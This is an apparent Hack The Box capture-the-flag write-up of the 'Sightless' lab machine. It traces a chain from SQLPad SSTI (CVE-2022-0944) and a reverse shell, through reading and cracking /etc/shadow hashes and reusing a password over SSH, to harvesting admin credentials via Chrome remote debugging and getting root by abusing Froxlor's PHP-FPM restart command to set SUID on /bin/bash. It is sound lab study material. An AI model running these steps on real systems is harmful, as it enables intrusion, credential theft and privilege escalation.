# Hack The Box – Sightless Write-up
![](images/1.png)

**Platform:** Hack The Box  
**Machine:** Sightless  
**Difficulty:** Easy  
**Operating System:** Linux  
**Target IP:** 10.10.11.32  
**Attacker IP:** 10.10.14.25

## 1. Overview

Sightless is an Easy-rated Linux machine that demonstrates how multiple security weaknesses can be chained together to obtain complete system access.

The initial foothold comes from an outdated SQLPad 6.10.0 installation vulnerable to Server-Side Template Injection (SSTI), tracked as CVE-2022-0944. By exploiting the connection testing functionality, I obtained a reverse shell as root inside a Docker container.

Further enumeration revealed password hashes in the container's `/etc/shadow` file. After cracking them with Hashcat, I recovered the password belonging to `michael`. Since the same password was reused on the host, I was able to access the actual machine through SSH.

During privilege enumeration, I discovered that another user, `john`, was running Google Chrome in headless mode with remote debugging enabled. By forwarding the relevant local ports over SSH, I inspected Chrome's browser activity and recovered Froxlor administrator credentials.

Finally, the Froxlor administration panel provided another privilege escalation opportunity. By creating a custom PHP-FPM version with a modified restart command, I managed to execute a script with root privileges. The script enabled the SUID permission on `/bin/bash`, resulting in root access.

---

# 2. Reconnaissance and Initial Access

## BS01 – SQLPad Remote Code Execution (CVE-2022-0944)

### 2.1. Identifying the Application

I started by adding the target hostname to my local `/etc/hosts` file.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ sudo nano /etc/hosts
```

Added the following entry:

```text
10.10.11.32 sqlpad.sightless.htb sightless.htb
```

After configuring the hostname, I accessed:

```text
http://sqlpad.sightless.htb/
```

The website was running SQLPad version 6.10.0.

Further research revealed that versions before 6.10.1 were affected by CVE-2022-0944, a template injection vulnerability in the connection testing endpoint.

This vulnerability could be abused to execute commands on the server.

### 2.2. Exploiting SQLPad

I located a public proof-of-concept for CVE-2022-0944 and prepared a Netcat listener on my attacker machine.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nc -lvnp 9001
```

Next, I moved into the downloaded exploit directory and executed the Python script.

```bash
iamwhoiam@stp369:~$ cd ~/HTB/Sightless/sqlpad-rce-exploit-CVE-2022-0944/
iamwhoiam@stp369:~/HTB/Sightless/sqlpad-rce-exploit-CVE-2022-0944$ python3 exploit.py http://sqlpad.sightless.htb 10.10.14.25 9001
```

The application returned an HTTP 400 response containing a connection-refused message for its local MySQL service. However, the payload was still processed, and the reverse connection arrived at my listener.

**Attacker Machine:**

```text
iamwhoiam@stp369:~$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [10.10.14.25] from (UNKNOWN) [10.10.11.32] 37632
```

The connection provided a shell running as root inside the SQLPad Docker container.

**Target Machine – Docker Container:**

```bash
root@container:/var/lib/sqlpad# id
uid=0(root) gid=0(root) groups=0(root)
```

Although the shell was functional, it was not fully interactive. I upgraded it using the available `script` utility.

```bash
root@container:/var/lib/sqlpad# /usr/bin/script -qc /bin/bash /dev/null
root@container:/var/lib/sqlpad# export TERM=xterm
```

On the attacker terminal, I suspended Netcat and configured the terminal before resuming it.

```bash
iamwhoiam@stp369:~$ stty raw -echo; fg
```

I now had a more stable interactive shell.

---

# 3. Docker Container to Host Access

## BS02 – Password Hash Extraction and SSH Access

### 3.1. Enumerating Password Hashes

Since the initial shell was running as root inside the container, I checked the system's shadow file for potentially useful password hashes.

**Target Machine – Container:**

```bash
root@container:/var/lib/sqlpad# cat /etc/shadow
```

Among the entries, two accounts were particularly interesting:

- root
- michael

Both accounts had SHA-512 crypt password hashes.

I copied the two hashes into a file on my attacker machine named `sightless.hashes`.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nano sightless.hashes
```

### 3.2. Cracking the Hashes

The hashes used the SHA-512 crypt format, which corresponds to Hashcat mode `1800`.

I used the RockYou password list to perform an offline dictionary attack.

```bash
iamwhoiam@stp369:~$ hashcat -m 1800 sightless.hashes /usr/share/wordlists/rockyou.txt
```

Hashcat successfully recovered both passwords.

The important discovery was the password belonging to `michael`.

### 3.3. Accessing the Host Through SSH

The recovered password also worked for the `michael` account on the actual Linux host.

This provided a straightforward way to move beyond the Docker container without requiring a traditional container escape exploit.

From my attacker machine, I connected through SSH:

```bash
iamwhoiam@stp369:~$ ssh michael@sightless.htb
```

After authentication, I checked the current account.

**Target Machine – SSH Session:**

```bash
michael@sightless:~$ id
uid=1000(michael) gid=1000(michael) groups=1000(michael)
```

I had successfully obtained access to the underlying host as `michael`.

---

# 4. Lateral Movement to Froxlor Administrator

## BS03 – Chrome Remote Debugging and Credential Discovery

### 4.1. Process Enumeration

With SSH access established, I began looking for running processes and unusual background services.

I transferred and executed `pspy64` to monitor processes without requiring root privileges.

**Target Machine:**

```bash
michael@sightless:~$ ./pspy64
```

During enumeration, I noticed several Google Chrome processes running under the user `john`.

One of the interesting process arguments was:

```text
--headless
--remote-debugging-port=0
--no-sandbox
```

This suggested that Chrome was running with remote debugging enabled.

Remote debugging can expose browser activity, including requests and potentially sensitive application data.

### 4.2. Discovering the Debugging Ports

Because Chrome was using an automatically assigned debugging port, I inspected the active TCP connections.

```bash
michael@sightless:~$ ss -tpn
```

Several connections were bound to localhost, including:

```text
127.0.0.1:43358
127.0.0.1:52450
127.0.0.1:34227
127.0.0.1:39764
127.0.0.1:53105
127.0.0.1:8080
```

These connections were useful for investigating the browser's debugging environment.

### 4.3. SSH Port Forwarding

Since the services were accessible only through localhost on the target, I forwarded the relevant ports to my attacker machine.

I opened another terminal on my local system and established the SSH tunnel.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh \
-L 43358:127.0.0.1:43358 \
-L 52450:127.0.0.1:52450 \
-L 34227:127.0.0.1:34227 \
-L 39764:127.0.0.1:39764 \
-L 53105:127.0.0.1:53105 \
-L 8080:127.0.0.1:8080 \
michael@sightless.htb
```

The forwarded ports were now accessible from my local machine.

### 4.4. Inspecting Chrome Sessions

I opened Chromium on my attacker machine and navigated to:

```text
chrome://inspect/#devices
```

Under the device discovery configuration, I added the forwarded localhost ports.

After enabling network target discovery, Chrome displayed the available remote browser sessions.

I selected the relevant session and clicked **Inspect**.

Inside the developer tools, I switched to the Network tab and enabled **Preserve log**.

I then examined the recorded requests and located a POST request sent to:

```text
index.php
```

Inspecting its Payload section revealed sensitive authentication information associated with the Froxlor administration panel.

This provided the credentials needed to access the administrative interface.

### 4.5. Alternative Method – Blind XSS

Another possible route involved CVE-2024-34070, a vulnerability affecting Froxlor.

By forwarding the web service running on the target's localhost port 8080, I could access the administration interface through my browser.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh -L 9090:127.0.0.1:8080 michael@sightless.htb
```

I added the local administration hostname to `/etc/hosts`:

```text
127.0.0.1 admin.sightless.htb
```

The administration panel was then available at:

```text
http://admin.sightless.htb:9090
```

Using Burp Suite, I intercepted the login request and investigated the vulnerable login-name handling.

The blind XSS approach could be used as an alternative way to create an administrative account.

The resulting administrator account provided access to Froxlor's management functionality.

---

# 5. Root Privilege Escalation

## BS04 – Froxlor PHP-FPM Command Execution

### 5.1. Understanding the Vulnerability

After obtaining Froxlor administrator access, I explored the available PHP-FPM configuration options.

The PHP-FPM version management functionality allowed administrators to define a restart command.

This was particularly interesting because the configured command could be executed with the privileges of the service managing PHP-FPM.

On this machine, the relevant operation ran with root privileges.

### 5.2. Preparing a Privilege Escalation Script

I returned to my existing SSH session as `michael` and created a script inside `/tmp`.

**Target Machine:**

```bash
michael@sightless:~$ nano /tmp/root.sh
```

The script contained:

```bash
#!/bin/bash
chmod +s /bin/bash
```

I saved the file and made it executable.

```bash
michael@sightless:~$ chmod 777 /tmp/root.sh
```

The objective was to set the SUID permission on Bash when the script was executed with root privileges.

### 5.3. Modifying PHP-FPM Settings

I logged in to the Froxlor administration panel using the administrator account.

Inside the dashboard, I navigated to:

```text
PHP → PHP-FPM Versions
```

I selected the option to create a new PHP version.

For the configuration, I used:

- **Short Description:** custom
- **PHP-FPM Restart Command:** `bash /tmp/root.sh`

After saving the new configuration, I navigated to:

```text
System → Settings → PHP-FPM
```

I disabled PHP-FPM and saved the settings.

Next, I enabled PHP-FPM again and saved the configuration.

This caused the configured restart command to execute.

### 5.4. Obtaining Root Access

After waiting briefly, I returned to my SSH session and checked the permissions of `/bin/bash`.

```bash
michael@sightless:~$ ls -l /bin/bash
```

The output showed that the SUID bit had been successfully enabled.

```text
-rwsr-sr-x 1 root root 1396520 Mar 14 2024 /bin/bash
```

With the SUID permission in place, I launched Bash in privileged mode.

```bash
michael@sightless:~$ /bin/bash -p
```

Finally, I verified my privileges.

```bash
bash-5.1# id
uid=1000(michael) gid=1000(michael) euid=0(root) egid=0(root) groups=0(root),1000(michael)
```
![](images/2.png)

The effective UID was now `0`, confirming successful root privilege escalation.

---

# 6. Conclusion

The Sightless machine demonstrates how several seemingly separate vulnerabilities and configuration mistakes can be chained together to compromise a Linux server.

The attack path involved four major stages:

1. **Initial Access:** SQLPad 6.10.0 template injection through CVE-2022-0944 provided root execution inside the Docker container.
2. **Host Access:** Password hashes extracted from the container were cracked using Hashcat, revealing a reused password for the host's `michael` account.
3. **Lateral Movement:** Chrome remote debugging exposed sensitive Froxlor administrator credentials through browser inspection.
4. **Privilege Escalation:** An improperly controlled PHP-FPM restart command allowed execution of a script as root, enabling SUID-based privilege escalation.

The most important lessons from this machine are the risks of outdated software, password reuse, exposed browser debugging interfaces, and allowing administrative users to configure arbitrary service commands.

Sightless was a good demonstration of how a complete compromise can happen through a chain of individually manageable security weaknesses.
